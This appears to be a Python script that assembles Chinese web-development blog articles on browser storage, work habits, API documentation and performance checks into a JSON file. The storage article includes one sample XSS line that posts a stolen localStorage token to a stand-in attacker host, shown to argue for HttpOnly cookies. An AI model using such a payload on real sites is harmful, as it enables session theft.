const 请求 = indexedDB.open('商店', 1)

请求.onupgradeneeded = (事) => {
  const 库 = 事.target.result
  if (!库.objectStoreNames.contains('商品')) {
    库.createObjectStore('商品', { keyPath: 'id' })
  }
}

请求.onsuccess = (事) => {
  const 库 = 事.target.result
  const 事务 = 库.transaction('商品', 'readwrite')
  const 仓 = 事务.objectStore('商品')
  仓.put({ id: 1, 名字: '牛奶', 价格: 10 })
  事务.oncomplete = () => console.log('存好了')
}
```

用库包一层：

```bash
npm i idb
```

```ts
import { openDB } from 'idb'

const 库 = await openDB('商店', 1, {
  upgrade(库) {
    if (!库.objectStoreNames.contains('商品')) {
      库.createObjectStore('商品', { keyPath: 'id' })
    }
  },
})

await 库.put('商品', { id: 1, 名字: '牛奶' })
const 一个 = await 库.get('商品', 1)
const 全部 = await 库.getAll('商品')
await 库.delete('商品', 1)
```

## 怎么选

| 场景 | 选 |
|---|---|
| 主题、语言偏好 | localStorage |
| 登录态 token | **别用 localStorage**，见下 |
| 表单草稿（当前标签页） | sessionStorage |
| 离线缓存商品数据 | IndexedDB |
| 需要服务器读的少量状态 | Cookie |

## 一个必须知道的坑：登录态别放 localStorage

```ts
// 危险
localStorage.setItem('令牌', token)
```

XSS 攻击里，`document.cookie` 拿不到 `HttpOnly` 的 cookie，但 `localStorage` 随便读：

```js
// 攻击者注入的脚本
fetch('https://坏站点.com/偷', {
  method: 'POST',
  body: localStorage.getItem('令牌'),
})
```

**推荐做法**：令牌放 `HttpOnly` cookie，JS 读不到。

```python
# Django
SESSION_COOKIE_HTTPONLY = True
SESSION_COOKIE_SECURE = True
SESSION_COOKIE_SAMESITE = 'Lax'
```

前端不需要读令牌，靠 `credentials: 'same-origin'` 自动带上。

## 另一个坑：localStorage 会存满

```ts
try {
  localStorage.setItem('大缓存', JSON.stringify(大数据))
} catch (错) {
  // QuotaExceededError: The quota has been exceeded
}
```

不 try/catch 的话，存满了会抛异常，可能中断整个流程。

```ts
function 安全存(键: string, 值: unknown): boolean {
  try {
    localStorage.setItem(键, JSON.stringify(值))
    return true
  } catch {
    // 存满了，清掉旧缓存再试一次
    try {
      localStorage.removeItem('旧缓存')
      localStorage.setItem(键, JSON.stringify(值))
      return true
    } catch {
      return false
    }
  }
}
```

## 跨标签页同步

```ts
// 标签页 A 改了主题
localStorage.setItem('主题', '暗')

// 标签页 B 要跟着变
window.addEventListener('storage', (事) => {
  if (事.key === '主题') {
    应用主题(事.newValue)
  }
})
```

`storage` 事件只在**其他**标签页触发，当前标签页不触发（自己要手动更新）。

## 同步 API 的性能问题

```ts
// 每次滚动都存 —— 每秒几十次同步写
window.addEventListener('scroll', () => {
  localStorage.setItem('位置', String(window.scrollY))
})
```

页面会卡。要节流：

```ts
let 定时: number | null = null
window.addEventListener('scroll', () => {
  if (定时) return
  定时 = window.setTimeout(() => {
    localStorage.setItem('位置', String(window.scrollY))
    定时 = null
  }, 300)
}, { passive: true })
```

## 一个实际的组合

购物车项目里：

```ts
// 主题偏好 → localStorage（永久、需要跨标签页）
localStorage.setItem('主题', 主题)

// 表单草稿 → sessionStorage（当前标签页、关掉就丢）
sessionStorage.setItem('下单草稿', JSON.stringify(地址))

// 商品离线缓存 → IndexedDB（数据量大）
await 库.put('商品', 商品)

// 登录态 → HttpOnly cookie（安全）
// 前端什么都不做，靠 credentials: 'same-origin'
```

## 容量测试

浏览器限制不同，实际能用多少要测：

```ts
async function 测容量(存储: Storage): Promise<number> {
  let 已用 = 0
  const 块 = 'x'.repeat(1024 * 100)     // 100KB
  try {
    for (let i = 0; i < 200; i++) {
      存储.setItem(`测试${i}`, 块)
      已用 += 块.length
    }
  } catch {
    // 满了
  }
  for (let i = 0; i < 200; i++) 存储.removeItem(`测试${i}`)
  return 已用 / 1024 / 1024
}
```

一般 Chrome 是 5MB（localStorage）、IndexedDB 能到几百 MB（受磁盘剩余空间限制）。
""",
    标签=["localStorage", "IndexedDB", "存储"],
)

加(
    "做了两年之后，我改了哪些习惯",
    "工程化",
    "2026-08-20",
    r"""
不是技术清单，是「实际做法上变了什么」。

## 一、从「先写代码」到「先画表」

以前：打开编辑器就写组件。

现在：先在纸上画有哪些表、字段、关系。半小时的事，能省掉后面改十几个文件的麻烦。

具体做法：

```
商品     id 名字 价格 库存 分类 上架 创建时间
购物车项  id 用户 商品 数量
订单     id 订单号 用户 状态 合计 创建时间
订单项   id 订单 商品 数量 单价
```

画完看一眼：「购物车项和订单项的字段几乎一样，要不要合并」——这种问题早期发现最省事。合并和不合并的代价差很远。

## 二、从「写完再测」到「边写边点」

以前：功能全写完才跑一遍，报错了一片片修。

现在：写完一个接口就 `curl` 一下，写完一个组件就在浏览器里点一下。

```bash
# 每写完一个接口
curl -s http://127.0.0.1:8000/商品/ | python -m json.tool | head -20
```

早期发现的问题，改动成本小。

## 三、从「出问题再看日志」到「先埋日志」

以前：用户报错了，翻日志发现什么都没记。

现在：写接口时就顺手加日志。

```python
def 下单(请求):
    日志.info('下单开始 用户=%s', 请求.user.id)
    ...
    日志.info('下单成功 订单号=%s', 订单.订单号)
```

两行代码，出事时能省两小时。

## 四、从「相信自己的记忆」到「写下来」

早期维护过一个三个月没碰的项目，改了模型忘了迁移没跑，报错查了半天。

现在：改完就写在 `交接说明.md` 里，哪怕只有一句话。

```markdown
## 2026-08-20
改了订单表，加了 付款时间 字段。跑 migrate。
```

## 五、从「一次提交一大堆」到「小步提交」

以前：一个功能写了三天，一次 `commit`。

现在：每完成一个能跑的小步骤就提交。

```bash
git commit -m "订单表加付款时间字段"
git commit -m "下单时记录付款时间"
git commit -m "订单详情显示付款时间"
```

好处：
- 出问题能 `git bisect` 定位
- 回滚只回一小步
- 提交信息本身就是变更记录

## 六、从「优化感觉慢的地方」到「先量再改」

以前：觉得列表慢，就去加缓存。加完还是慢。

现在：先开 DevTools 看 Network，看到「接口 2100ms」，才知道该优化接口。

```bash
# 后端也要量
python -c "
import time
起 = time.perf_counter()
list(商品.objects.filter(上架=True)[:20])
print(f'{(time.perf_counter()-起)*1000:.0f}ms')
"
```

**没有数字的优化都是猜。**

## 七、从「所有错误都 catch」到「分层处理」

以前：

```ts
try {
  await 接口.下单()
} catch (e) {
  console.log(e)
}
```

现在：明确每个 catch 要做什么。

```ts
try {
  await 接口.下单()
} catch (错) {
  if (错 instanceof 网络错误) {
    提示('网络不太好，请重试')            // 用户能理解的话
    上报(错)
  } else if (错 instanceof 业务错误) {
    提示(错.message)                      // 后端给的话
  } else {
    提示('出了点问题，请稍后再试')        // 兜底
    上报(错, { 严重: true })              // 需要人看
  }
}
```

## 八、从「功能能跑就行」到「边界也要想」

以前：只测「正常流程」——填对了能提交。

现在：会想这些。

- 数据为空
- 网络断了
- 用户连点两次
- 金额是 0
- 列表有一万条
- 浏览器后退
- 直接改 URL

这些场景测一遍，能发现不少真问题。

## 九、从「用最新最酷的」到「用能解决的」

早期看到新框架就想用。现在会问：「这个项目真的需要吗？」

```ts
// 需要一个防抖 —— 不用装 lodash
function 防抖(fn, 等待 = 300) {
  let 定时: number | null = null
  return (...参数: unknown[]) => {
    if (定时) clearTimeout(定时)
    定时 = window.setTimeout(() => fn(...参数), 等待)
  }
}
```

十行代码 vs 70KB 依赖。**判断标准是「这份需求值不值得引入依赖」。**

## 十、从「一个人能跑」到「别人也能跑」

以前：只在自己机器上能跑。换个环境各种报错。

现在：文档写清从零开始的每一步。

```bash
python -m venv venv
source venv/bin/activate
pip install -r requirements.txt
cp .env.example .env      # 编辑填值
python manage.py migrate
python manage.py runserver
```

每条都能复制执行。`cp .env.example .env` 这一步特别容易漏 —— 漏了后面全是密钥错误。

## 十一、从「改完就完」到「改完写清楚为什么」

```python
# 以前
商品.状态 = '上架'

# 现在
# 必须带状态条件：并发下两个请求同时上架，
# 后一个会覆盖前一个的库存快照。
影响 = 商品.objects.filter(pk=编号, 状态='下架').update(状态='上架')
if 影响 == 0:
    raise ValueError('商品已经是上架状态')
```

注释写「为什么」，不写「是什么」。

## 十二、从「怕改」到「敢改」

早期不敢动别人的代码，也不敢重构自己的。

后来发现：**有测试、有小步提交、有备份，就敢改。**

```bash
git commit -m "重构前先存档"
# 改坏了 git reset --hard HEAD
```

安全感不来自「不改」，来自「坏了能回来」。

## 一个总结

真正的进步不在「多学了几个框架」，在：

- 知道**先量再改**
- 知道**边界比正常路径更容易出问题**
- 知道**写下来比记住更可靠**
- 知道**小步前进比大步飞跃安全**

这些跟用什么语言、什么框架没关系，换项目也能用。
""",
    标签=["习惯", "复盘"],
)

加(
    "写接口文档时的几个具体做法",
    "接口联调",
    "2026-09-20",
    r"""
文档写得好，联调省一半时间。几个具体做法。

## 一、每个接口写清四件事

```markdown
## GET /商品/

按条件查商品列表。

### 请求参数

| 名字 | 类型 | 必填 | 说明 |
|---|---|---|---|
| 分类 | string | 否 | 分类别名，留空查全部 |
| 找 | string | 否 | 关键词，匹配名字 |
| 页 | number | 否 | 默认 1 |
| 每页 | number | 否 | 默认 20，最多 100 |

### 响应

```json
{
  "成功": true,
  "数据": {
    "列表": [
      { "id": 1, "名字": "牛奶", "价格": 10.5, "库存": 20, "分类": "生鲜" }
    ],
    "总数": 137,
    "页": 1,
    "每页": 20,
    "总页": 7
  }
}
```

### 失败

| 状态码 | 错误代码 | 说明 |
|---|---|---|
| 400 | 参数错误 | 每页超过 100 |
| 401 | 未登录 | 需要登录才能看 |
```

四件事：**参数、成功示例、失败情况、边界**。

## 二、示例用真实数据

```json
// 不要
{ "id": 0, "名字": "string", "价格": 0 }

// 要
{ "id": 1, "名字": "牛奶", "价格": 10.5 }
```

`"string"` 那种占位看不出字段含义。真实数据一眼能懂。

## 三、写清单位

```json
{
  "价格分": 1050,        // 单位：分
  "创建时间": "2026-09-20T10:30:00+08:00",   // ISO 8601，带时区
  "库存": 20             // 单位：件
}
```

**字段名里带单位**比在注释里说更可靠。`价格分` 不会有人误解。

## 四、写清 null 和空值

```json
{
  "id": 1,
  "优惠券": null,           // 没有优惠券时是 null，不是省略
  "备注": ""                // 没填时是空串
}
```

不写清的话，前端不知道是「没这个字段」还是「值为空」。

## 五、分页统一格式

所有列表接口用同一套：

```json
{
  "列表": [...],
  "总数": 137,
  "页": 1,
  "每页": 20,
  "总页": 7
}
```

前端写一次封装，所有列表都能用。

## 六、错误码用有意义的字符串

```json
// 不要：只有数字
{ "错误": { "代码": 5001 } }

// 要：可读的代码
{ "错误": { "代码": "库存不足", "信息": "牛奶只剩 2 件" } }
```

前端能按 `代码` 分支处理，按 `信息` 直接显示。

## 七、写清鉴权

```markdown
## 鉴权

除 `/商品/` 和 `/登录/` 外，所有接口需要登录。

登录后浏览器自动带 cookie，前端不用手动传 token：

```js
fetch('/购物车/', { credentials: 'same-origin' })
```

未登录时返回：

```json
{ "成功": false, "错误": { "代码": "未登录", "信息": "请先登录" } }
```
```
Status: 401
```

## 八、给一个能跑的 curl

```bash
curl -X POST http://127.0.0.1:8000/购物车/ \
  -H "Content-Type: application/json" \
  -H "Cookie: sessionid=xxx" \
  -d '{"商品编号": 1, "数量": 2}'
```

联调时对方能直接复制执行，比看文档猜快。

## 九、标注哪些字段会变

```markdown
### 商品对象

| 字段 | 类型 | 说明 |
|---|---|---|
| id | number | 商品编号 |
| 名字 | string | 商品名 |
| 价格分 | number | 单价（分） |
| 库存 | number | 剩余库存，**每次请求都变** |
| 版本 | number | 数据版本，用于乐观锁 |
```

`库存` 这种高频变化要和 `名字` 这种稳定的区分开。前端才知道哪些要实时刷、哪些能缓存。

## 十、变更记录

```markdown
## 变更

### 2026-09-20
- `GET /商品/` 加 `找` 参数（关键词搜索）
- `商品` 对象加 `版本` 字段

### 2026-08-15
- `POST /订单/` 的 `数量` 上限从 999 改成 99
```

前端对接时能看出「什么时候改了什么」，不用重读整份文档。

## 十一、给前端一份 TS 类型

```ts
// types/api.ts —— 和后端文档一一对应
export interface 商品 {
  id: number
  名字: string
  价格分: number
  库存: number
  版本: number
}

export interface 分页<T> {
  列表: T[]
  总数: number
  页: number
  每页: number
  总页: number
}

export interface 响应<T> {
  成功: boolean
  数据?: T
  错误?: { 代码: string; 信息: string }
}
```

**这份类型就是可执行的文档** —— 前端写错了编译就报。

## 十二、自动生成（可选）

Django + DRF 可以用 `drf-spectacular`：

```bash
pip install drf-spectacular
```

```python
# settings.py
INSTALLED_APPS += ['drf_spectacular']

REST_FRAMEWORK = {
    'DEFAULT_SCHEMA_CLASS': 'drf_spectacular.openapi.AutoSchema',
}
```

```python
# urls.py
from drf_spectacular.views import SpectacularAPIView, SpectacularSwaggerView

urlpatterns += [
    path('api/schema/', SpectacularAPIView.as_view()),
    path('api/docs/', SpectacularSwaggerView.as_view(url_name='schema')),
]
```

`/api/docs/` 是可交互的 Swagger 页面。

**优点**：代码即文档，不会不同步。
**缺点**：注释要写得规范，不然生成的文档很简陋。

## 一个实际效果

我做完这套之后，联调时间从「来回问两小时」变成「自己看文档二十分钟」。

关键不是文档多全，是**有没有把这四样写清**：

1. 字段名和单位
2. 成功和失败的完整示例
3. 空值怎么表示
4. 鉴权怎么做

这四样不清楚，其他写得再漂亮也没用。
""",
    标签=["文档", "接口", "联调"],
)

加(
    "项目结束后再做一次性能体检",
    "性能优化",
    "2026-10-20",
    r"""
上线一段时间后跑一遍体检，看有没有悄悄退化的。

## 一、先建基线

没有基线就没法比。记录这些数字：

| 指标 | 目标 | 现在 |
|---|---|---|
| 首页首屏 | < 1.5s | ? |
| 商品列表接口 | < 200ms | ? |
| 商品详情接口 | < 100ms | ? |
| 首页体积（JS+CSS） | < 300KB | ? |
| 图片总量（首屏） | < 1MB | ? |

测法：

```bash
# 接口耗时
for i in 1 2 3; do
  curl -o /dev/null -s -w "%{time_total}\n" http://127.0.0.1:8000/商品/
done

# 页面体积
curl -s http://127.0.0.1:8094/文章/ | wc -c
```

## 二、数据库体检

### 慢查询

```sql
-- 看有没有开
SHOW VARIABLES LIKE 'slow_query_log';

-- 开
SET GLOBAL slow_query_log = 'ON';
SET GLOBAL long_query_time = 0.5;
```

跑一天后看日志：

```bash
sudo grep -c "Query_time" /var/log/mysql/slow.log
sudo head -50 /var/log/mysql/slow.log
```

### 没用的索引

```sql
-- MySQL 8：看索引使用情况
SELECT
  table_name AS 表,
  index_name AS 索引,
  rows_selected AS 使用次数
FROM performance_schema.table_io_waits_summary_by_index_usage
WHERE index_name IS NOT NULL
  AND index_name != 'PRIMARY'
  AND rows_selected = 0
ORDER BY table_name;
```

`使用次数 = 0` 的索引就是白建的 —— 占空间、拖慢写入。

### 表大小

```sql
SELECT
  table_name AS 表,
  ROUND(data_length / 1024 / 1024, 1) AS 数据MB,
  ROUND(index_length / 1024 / 1024, 1) AS 索引MB,
  table_rows AS 行数
FROM information_schema.tables
WHERE table_schema = '商店'
ORDER BY data_length DESC;
```

数据不大但索引很大，说明建了太多索引。

## 三、N+1 复查

```python
# 开发环境打 SQL
LOGGING = {
    'loggers': {'django.db.backends': {'level': 'DEBUG', 'handlers': ['控制台']}},
    'handlers': {'控制台': {'class': 'logging.StreamHandler'}},
}
```

然后每个页面点一遍，数 SQL 条数：

```python
from django.test import Client
from django.db import connection, reset_queries
from django.test.utils import override_settings

@override_settings(DEBUG=True)
def 数查询(路径):
    reset_queries()
    Client().get(路径)
    n = len(connection.queries)
    print(f'{路径}: {n} 条 SQL')
    return n

for 路径 in ['/文章/', '/文章/?类=生鲜', '/文章/牛奶/', '/购物车/']:
    数查询(路径)
```

> 5 条就该查查是不是漏了 `select_related`。

## 四、前端体积

```bash
npm run build
```

看产物：

```bash
ls -lh dist/assets/*.js | sort -k5 -h -r | head
```

Vite 有可视化工具：

```bash
npm i -D rollup-plugin-visualizer
```

```js
// vite.config.js
import { visualizer } from 'rollup-plugin-visualizer'

export default defineConfig({
  plugins: [vue(), visualizer({ open: true })],
})
```

`npm run build` 后自动打开一张图，能看到每个包占多少。

**常见的大块**：整个 UI 库、整个 lodash、moment.js（换 dayjs）、没按需引入的图标。

## 五、前端运行时

Lighthouse（DevTools → Lighthouse）：

| 指标 | 目标 |
|---|---|
| FCP（首次内容绘制） | < 1.8s |
| LCP（最大内容绘制） | < 2.5s |
| CLS（布局偏移） | < 0.1 |
| TBT（主线程阻塞） | < 200ms |

**CLS 最容易被忽略**。图片没写 `width/height`、字体加载后重新排版、异步内容插入导致页面跳动 —— 这些都会让 CLS 升高。

## 六、静态资源

```nginx
# 带 hash 的文件长期缓存
location ~* \.(js|css|woff2)$ {
    expires 1y;
    add_header Cache-Control "public, immutable";
}

# HTML 不缓存（要拿最新的）
location ~* \.html$ {
    add_header Cache-Control "no-cache";
}
```

检查：

```bash
curl -I https://商店.com/静态/index-a1b2c3.js | grep -i cache
```

应该有 `Cache-Control: public, max-age=31536000, immutable`。

## 七、一个实际的体检结果

项目上线三个月后的数据：

| 项目 | 上线时 | 三个月后 | 问题 |
|---|---|---|---|
| 首页 JS | 180KB | 620KB | 加了几个库没按需引 |
| 商品列表接口 | 180ms | 450ms | 数据涨到 8000 条，缺索引 |
| SQL 条数（列表页） | 2 | 22 | 新加的字段没预取 |
| 未使用的索引 | 0 | 3 | 试过又没删 |
| 图片总量 | 1.2MB | 4.5MB | 上传时没压缩 |

四个问题都是慢慢长出来的。

## 八、修复

### 一、按需引入

```ts
// 之前
import _ from 'lodash'
_.debounce(...)

// 之后：只引一个函数
import debounce from 'lodash/debounce'
```

或者干脆自己写（防抖十行代码）。

### 二、补索引

```sql
-- 列表查询：上架 + 按时间倒序
CREATE INDEX idx_上架时间 ON 商店_商品 (上架, 创建时间 DESC);
```

450ms → 90ms。

### 三、补预取

```python
商品们 = (
    商品.objects
    .filter(上架=True)
    .select_related('分类')
    .prefetch_related('标签们')
)
```

22 条 SQL → 3 条。

### 四、上传时压缩

```python
from PIL import Image

def 压缩并保存(文件, 最大边=1600):
    图 = Image.open(文件)
    图.thumbnail((最大边, 最大边), Image.LANCZOS)
    图.save(路径, quality=82, optimize=True)
```

4.5MB → 1.1MB。

## 九、什么时候体检

| 时机 | 为什么 |
|---|---|
| 上线后一周 | 有真实流量，能看出问题 |
| 每次大功能上线后 | 新加的代码可能拖慢 |
| 每月一次 | 发现慢慢长出来的退化 |
| 用户反映慢时 | 有具体场景好定位 |

## 十、一个习惯

把上面那些数字记进一个文件：

```markdown
# 性能记录

## 2026-10-20
首页 JS      620KB → 210KB
列表接口     450ms → 90ms
SQL 条数     22 → 3
首屏图片     4.5MB → 1.1MB

发现：三个未使用索引，已删。

## 2026-07-15（上线）
首页 JS      180KB
列表接口     180ms
SQL 条数     2
首屏图片     1.2MB
```

有记录才能看出「是不是在变慢」，也才知道优化有没有效果。
""",
    标签=["性能", "体检", "优化"],
)

输出 = os.path.join(os.path.dirname(os.path.abspath(__file__)), "_清单_12.json")
with open(输出, "w", encoding="utf-8") as f:
    json.dump(清单, f, ensure_ascii=False, indent=2)

print(f"生成 {输出}  共 {len(清单)} 篇")
总 = 0
for 项 in 清单:
    字 = len(re.sub(r"\s", "", 项["正文"]))
    总 += 字
    print(f"  {项['日期']}  {项['分类']:12} {字:5}字  {项['标题']}")
print(f"\n共 {总} 字")
